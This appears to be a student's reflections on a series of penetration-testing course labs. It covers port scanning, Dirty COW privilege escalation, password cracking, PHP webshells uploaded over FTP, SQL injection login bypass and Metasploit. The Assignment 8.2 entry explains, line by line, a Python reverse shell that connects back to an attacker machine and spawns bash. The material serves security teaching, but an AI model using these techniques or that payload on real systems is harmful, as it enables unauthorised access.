### Activity 2.1
In this lab I struggled to get the one liner commands to work properly. I was unsure what to actually use grep for at first in the first command, but it was used to display only the IP's in the output. Also, when I was trying to write out the bash script file to run nmap -sn I had a hard time because it had been a long time since I had written a script, so I did not really remember what to write. The script I used runs the nmap command and uses grep to see if the host is up, and then if that parameter is fulfilled it displays the IP. Another thing to remember is when you open a file in the command prompt to edit, make sure you use sudo nano "filename" or you will not be able to save the changes you make.

### Port Scanning 2
During this lab I had one problem. When I was trying to run the nmap command to scan the ports 1-6000 after enabling printer and file sharing it wouldn't show the 3 other open ports. It turns out that my VM's network profile is set to public rather than private, so I had to change the printer and file sharing settings for the public section not the private section. This lab taught me how to use flags for nmap that I do not have experience with, like -A and -Pn. 

### Activity 3.1
In this lab I ran into some issues that were out of my control. The DNS server was not connected to any IPs I tried to use the nslookup command. This unfortunately led to me being unable to complete some of the deliverables. I was still able to get my DNS resolver script to run in a successful way, it unfortunately just did not work for this assignment because the DNS server is not set up right. I did successfully get the zone transfer part to work. 

### Activity 4.1
In this lab I used different commands to try to exploit the cupcake machine. The biggest issue I ran into while doing this lab was trying to gain root access on the cupcake machine. I could not figure out how to get my cow file to run, but it turns out it was because the machine had not been restored after other people had used it. I ended up opening the /tmp/passwd.bak file and changing the name of the file, this allowed me to run ./cow and create a user and password so I could gain root access on the system. 

### Lab 5.1
In this lab I did not run into many issues. One issue I had was looking for the hidden directory using dirb, the problem was I was using http://10.0.x.x/bios when i should have just been using http://10.0.x.x/. I also struggled and was unable to find samwise's ssh password. I could not find Peregrin's password for httpd either. 

### Lab 6.1
In this lab I did not run into any trouble. All of the commands worked correctly, it just took a long time since I had to use rockyou.txt as the wordlist for both hashcat and JtR. I think that using generated passwords and keeping them in a password manger is very important because there are so many kinds of leaked passwords that are easily findable. Its important to have very unique, hard to crack passwords.

### Lab 7.1
In this lab I ran into one issue when I was trying to run the curl command to create the bash script file. When creating a file using the curl and a backdoor php you have to put the part of the command after curl in quotation marks. One mistake made by Pippin's administrator is having an open ftp port that is easily accessible. This allows someone to access important files on Pippin's system, like the php file I used to find the peregrin.took accounts password. I could then easily start an ssh session to that system. I was able to relatively easily crack the password for Pippin as well because it is very simple. Making the password harder to guess is important because it makes it harder to crack. 

### Assignment 8.1
During this assignment I ran into some issues with figuring out how to get the first curl command to run so I could dump the passwd file. I ended up running the command with the php file I created in the webshells 7.1 assignment, rather than the simple-backdoor.php and that worked. I used weevely to create my own php agent, which I then added to the Pippin server via ftp. I then started a weevely session and I was able to dump the passwd file with that.

### Assignment 8.2
During this assignment I did not run into any serious issues. The command I used for the Pippin reverse shell was a bit different then what was suggested. The command I used sends the full reverse shell command directly in the URL, so everything happens in one request rather than creating a separate file that would have to be run separately. Here is a breakdown of the python command I used for the last deliverable:
* **import socket,subprocess,os**: this imports the libraries that are needed, socket for network connections, subprocess to run shell commands, and os to manipulate file descriptors.
* **s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)**: this creates a TCP socket, AF_INET means IPv4 and SOCK_STREAM means TCP
* **s.connect(("10.0.17.32",4449))**: this connects that socket back to my Kali machine on port 4449
* **os.dup2(s.fileno(),0) os.dup2(s.fileno(),1) os.dup2(s.fileno(),2)**: this redirects the three standard streams which are 0, 1, and 2. 0 is stdin, 1 is stdout, and 2 is stderr, all three of these get pointed to the socket so that everything that is typed in nc gets sent as input, and all the output comes back to me.
* **subprocess.call("/bin/bash",shell=True)**: this spawns a bash shell using the OS to launch it, and because the previous lines already redirected all input and output to the socket, the shell appears in my Kali nc terminal instead of on the target machine.

### Lab 9.2
This lab was exploiting gloin.shire.org, and I did not run into many issues with this lab. One main issue I ran into was when I was trying to ssh into the gloin system I was using "admin" in the command and it wasn't working because it was actually "administrator". One thing I had to do some research on was what sql injection would let me bypass the login page that you get when you look up 10.0.5.31. 

### Activity 11.1
Using Metasploit was easier than when I did the pervious lab, but it was only really easy because I already had the passwords I needed to gain access to Nancurinir from the previous lab. I think the benefits of doing the hands on way is that you get to see all the details as you go, while with Metasploit I only saw very basic information. It was nice to be able to have a way to just find the exploits associated with phpmyadmin rather than having to research each one. One issue I ran into with this lab was I accidently forgot to add "/" to the end of "/phpmyadmin" when setting it as the target uri, so it wasn't connecting.